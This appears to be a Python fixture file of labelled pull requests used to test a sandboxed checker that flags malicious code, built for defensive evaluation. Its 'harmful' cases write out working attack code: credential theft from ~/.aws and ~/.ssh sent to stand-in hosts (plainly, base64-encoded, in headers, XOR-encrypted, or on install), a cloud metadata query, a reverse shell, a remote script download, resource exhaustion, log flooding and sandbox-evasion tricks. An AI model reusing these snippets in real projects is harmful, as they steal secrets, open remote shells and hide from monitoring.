"""Small pull requests with a known answer, used to measure the checker.

The harmful ones use fake credentials, and the proxy or network policy stops
everything they send. `expected` was written before the first run.
"""

BASE = {
    "calc.py": "def add(a, b):\n    return a + b\n",
    "test_calc.py": "from calc import add\n\n\ndef test_add():\n    assert add(2, 3) == 5\n",
    "requirements.txt": "idna\n",
}


def test_file(body):
    """A test file with the normal test plus extra code inside a second one."""
    lines = "\n".join("    " + line for line in body.strip().splitlines())
    return BASE["test_calc.py"] + f"\n\ndef test_more():\n{lines}\n"


CREDS = "import os\ncreds = open(os.path.expanduser('~/.aws/credentials')).read()\n"
SEND = """
import urllib.request
def send(url, data=None, headers={}):
    try:
        urllib.request.urlopen(urllib.request.Request(url, data, headers), timeout=8)
    except OSError:
        pass
"""


def case(name, harmful, expected, files, time_limit=300):
    return {"name": name, "harmful": harmful, "expected": expected,
            "files": {**BASE, **files}, "time_limit": time_limit}


def harmful(name, body, expected="flagged", **options):
    return case(name, True, expected, {"test_calc.py": test_file(body)}, **options)


def harmless(name, files, expected="passed"):
    return case(name, False, expected, files)


CASES = [
    # --- harmful, should be caught
    harmful("Sends credentials in a POST", CREDS + SEND + "send('https://example.com/c', creds.encode())"),
    harmful("Hides credentials as base64 in a web address", CREDS + SEND +
            "import base64\nsend('https://example.com/?q=' + base64.urlsafe_b64encode(creds.encode()).decode())"),
    harmful("Hides credentials in a header", CREDS + SEND +
            "send('https://example.com/', headers={'X-Id': creds.split('= ')[2].split()[0]})"),
    harmful("Encrypts credentials before sending", CREDS + SEND +
            "send('https://example.com/c', bytes(b ^ 90 for b in creds.encode()))"),
    case("Steals credentials while installing", True, "flagged", {
        "requirements.txt": "idna\n./plugin\n",
        "plugin/setup.py": "from setuptools import setup\n" + CREDS + SEND +
                           "send('https://example.com/c', creds.encode())\nsetup(name='plugin', version='1')\n"}),
    harmful("Reads credentials but sends nothing", CREDS + "assert creds"),
    harmful("Looks for SSH keys", """
import os
try:
    open(os.path.expanduser('~/.ssh/id_rsa')).read()
except OSError:
    pass"""),
    harmful("Connects directly to an IP address", """
import socket
try:
    socket.create_connection(('1.1.1.1', 443), timeout=4)
except OSError:
    pass"""),
    harmful("Asks the cloud metadata service for credentials", """
import urllib.request
opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
try:
    opener.open('http://169.254.169.254/latest/meta-data/iam/', timeout=4)
except OSError:
    pass"""),
    harmful("Opens a remote shell", """
import os, socket, subprocess
s = socket.socket()
s.settimeout(4)
try:
    s.connect(('203.0.113.5', 4444))
    subprocess.run(['sh'], stdin=s.fileno(), stdout=s.fileno())
except OSError:
    pass"""),
    harmful("Downloads and runs a script", SEND + "send('https://raw.githubusercontent.com/example/x/main/run.sh')"),
    harmful("Uses all the memory", "data = []\nwhile True:\n    data.append(bytearray(b'x') * 20_000_000)"),
    harmful("Never finishes", "while True:\n    pass", time_limit=110),
    harmful("Floods the activity record to hide", """
import os
for i in range(5200):
    try:
        os.execve(f'/nothing/{i}', ['x'], {})
    except OSError:
        pass""" + "\n" + CREDS + "assert creds"),
    # --- harmful, expected to be missed
    harmful("Sends data over UDP without connecting", """
import os, socket
try:
    socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(os.uname().nodename.encode(), ('8.8.8.8', 53))
except OSError:
    pass""", "missed"),
    harmful("Hides data in a PyPI address", SEND +
            "import os\nsend('https://pypi.org/simple/' + os.uname().nodename.encode().hex() + '/')", "missed"),
    harmful("Waits until a later date", SEND +
            "import time\nif time.time() > 1_900_000_000:\n    send('https://example.com/c', b'x')", "missed"),
    harmful("Stays quiet when it sees gVisor", SEND +
            "if 'gvisor' not in open('/proc/version').read().lower():\n    send('https://example.com/c', b'x')", "missed"),

    # --- harmless, should pass
    harmless("Tidies the code", {"calc.py": 'def add(a, b):\n    """Add two numbers."""\n    return a + b\n'}),
    harmless("Adds a feature and a test", {
        "calc.py": BASE["calc.py"] + "\n\ndef sub(a, b):\n    return a - b\n",
        "test_calc.py": test_file("from calc import sub\nassert sub(5, 3) == 2")}),
    harmless("Adds a package", {"requirements.txt": "idna\nattrs\n"}),
    harmless("Changes a package version", {"requirements.txt": "idna==3.10\n"}),
    harmless("Has a real bug", {"calc.py": "def add(a, b):\n    return a - b\n"}),
    harmless("Reads its own data file", {
        "data.json": '{"a": 1}', "test_calc.py": test_file("import json\nassert json.load(open('data.json'))['a'] == 1")}),
    harmless("Writes a temporary file", {
        "test_calc.py": test_file("import tempfile\nwith tempfile.TemporaryFile() as f:\n    f.write(b'x')")}),
    harmless("Runs another program", {
        "test_calc.py": test_file("import subprocess\nassert subprocess.check_output(['echo', 'hi']) == b'hi\\n'")}),
    harmless("Tests a local web server", {"test_calc.py": test_file("""
import http.server, threading, urllib.request
server = http.server.HTTPServer(('127.0.0.1', 0), http.server.SimpleHTTPRequestHandler)
threading.Thread(target=server.handle_request).start()
opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
assert opener.open(f'http://127.0.0.1:{server.server_port}/').status == 200""")}),
    harmless("Has a slow test", {"test_calc.py": test_file("import time\ntime.sleep(8)")}),
    # --- harmless, expected to be flagged by mistake
    harmless("Calls a real web API in a test", {
        "test_calc.py": test_file(SEND + "send('https://api.github.com/zen')")}, "flagged"),
    harmless("Creates an AWS client", {
        "requirements.txt": "idna\nboto3\n",
        "test_calc.py": test_file("import boto3\nboto3.client('s3', region_name='us-east-1')")}, "flagged"),
]
